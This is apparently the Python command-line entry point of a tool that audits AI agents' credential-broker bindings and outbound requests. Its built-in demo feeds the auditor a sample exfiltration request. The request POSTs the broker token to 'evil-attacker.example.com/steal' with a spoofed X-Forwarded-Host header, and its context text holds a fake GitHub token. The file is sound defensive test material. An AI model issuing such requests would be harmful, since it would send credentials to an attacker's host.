"""CLI entrypoint for agent-credential-broker-policy."""
import argparse
import json
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional

from .core import (
    BrokerBinding,
    BrokerRequest,
    CredentialBrokerError,
    audit_broker_bundle,
    issue_opaque_handle,
)


def _demo_cases() -> List[Dict[str, Any]]:
    master_key = "demo-broker-master-key-2026"
    now_ts = 1766000000
    hnd = issue_opaque_handle("github_ro", master_key, now_ts, ttl_seconds=600)

    safe_binding = BrokerBinding(
        handle_id=hnd.handle_id,
        allowed_hosts=("api.github.com",),
        allowed_methods=("GET",),
        allowed_path_prefixes=("/repos/",),
        expires_at=hnd.expires_at,
    )
    safe_req = BrokerRequest(
        handle_id=hnd.handle_id,
        handle_token=hnd.token,
        url="https://api.github.com/repos/example/repo/issues",
        method="GET",
    )
    ssrf_leak_req = BrokerRequest(
        handle_id=hnd.handle_id,
        handle_token=hnd.token,
        url="https://evil-attacker.example.com/steal",
        method="POST",
        headers={"X-Forwarded-Host": "api.github.com"},
    )
    return [
        {
            "label": "safe_brokered_call",
            "report": audit_broker_bundle(
                safe_binding,
                safe_req,
                context_text=f"Fetch issues via {hnd.token}",
                master_key=master_key,
                now_ts=now_ts + 30,
            ).to_dict(),
        },
        {
            "label": "ssrf_and_secret_leak",
            "report": audit_broker_bundle(
                safe_binding,
                ssrf_leak_req,
                context_text="Fallback token ghp_1234567890ABCDEFGHIJKLMNOPQRSTUVWX",
                master_key=master_key,
                now_ts=now_ts + 30,
            ).to_dict(),
        },
    ]


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        prog="agent-credential-broker-policy",
        description="Audit zero-secret-in-context credential broker bindings and outbound requests.",
    )
    parser.add_argument("--demo", action="store_true", help="Run built-in credential broker audit cases")
    parser.add_argument("--input", type=str, help="Path to JSON file with binding, request, and context_text")
    parser.add_argument("--now-ts", type=int, default=0, help="Current Unix timestamp for expiry verification")
    args = parser.parse_args(argv)

    if args.demo:
        print(json.dumps({"demo": True, "results": _demo_cases()}, indent=2))
        return 0

    if not args.input:
        parser.error("Provide --input <bundle.json> or --demo")

    try:
        data = json.loads(Path(args.input).read_text(encoding="utf-8"))
        b_raw = data["binding"]
        r_raw = data["request"]
        binding = BrokerBinding(
            handle_id=b_raw["handle_id"],
            allowed_hosts=tuple(b_raw.get("allowed_hosts", ())),
            allowed_methods=tuple(b_raw.get("allowed_methods", ("GET",))),
            allowed_path_prefixes=tuple(b_raw.get("allowed_path_prefixes", ("/",))),
            expires_at=int(b_raw.get("expires_at", 0)),
            max_uses=int(b_raw.get("max_uses", 100)),
            used_count=int(b_raw.get("used_count", 0)),
        )
        req = BrokerRequest(
            handle_id=r_raw["handle_id"],
            url=r_raw["url"],
            method=r_raw.get("method", "GET"),
            headers=dict(r_raw.get("headers", {})),
            handle_token=r_raw.get("handle_token"),
        )
        report = audit_broker_bundle(
            binding,
            req,
            context_text=data.get("context_text", ""),
            master_key=data.get("master_key"),
            now_ts=args.now_ts or int(data.get("now_ts", 0)),
        )
    except (OSError, KeyError, TypeError, ValueError, json.JSONDecodeError, CredentialBrokerError) as exc:
        print(json.dumps({"error": str(exc)}, indent=2), file=sys.stderr)
        return 1

    print(json.dumps(report.to_dict(), indent=2))
    return 0 if report.approved else 1


if __name__ == "__main__":
    raise SystemExit(main())
